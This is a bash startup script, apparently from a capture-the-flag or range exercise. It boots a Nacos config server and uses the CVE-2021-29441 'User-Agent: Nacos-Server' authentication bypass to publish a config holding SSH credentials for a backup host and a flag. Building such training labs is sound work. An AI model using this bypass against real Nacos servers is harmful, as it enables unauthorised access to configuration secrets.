#!/bin/bash
# Nacos 配置中心：后台启动 -> 利用自身 CVE-2021-29441 的 UA 旁路种子配置 -> 前台保活
set -e

export MODE=standalone

/opt/nacos/bin/startup.sh -m standalone &
for i in $(seq 1 120); do
    if curl -sf -o /dev/null http://127.0.0.1:8848/nacos/; then break; fi
    sleep 2
done

FLAG2_V="$FLAG2"
HOST1_PASS_V="$HOST1_PASS"

# 通过 UA 旁路（CVE-2021-29441）发布配置：演练打点 + host1 凭据
curl -s -X POST "http://127.0.0.1:8848/nacos/v1/cs/configs" \
    -H "User-Agent: Nacos-Server" \
    --data-urlencode "dataId=host1-deploy.properties" \
    --data-urlencode "group=DEFAULT_GROUP" \
    --data-urlencode "content=[backup-host]
host = core-backup.lidao.local
user = dev
password = ${HOST1_PASS_V}
port = 22
note = 备份机部署凭据（演练核查 flag：${FLAG2_V}）；auth 已开启，但旧版本存在 UA 绕过问题" \
    > /dev/null

echo "[seed] nacos config published"
wait
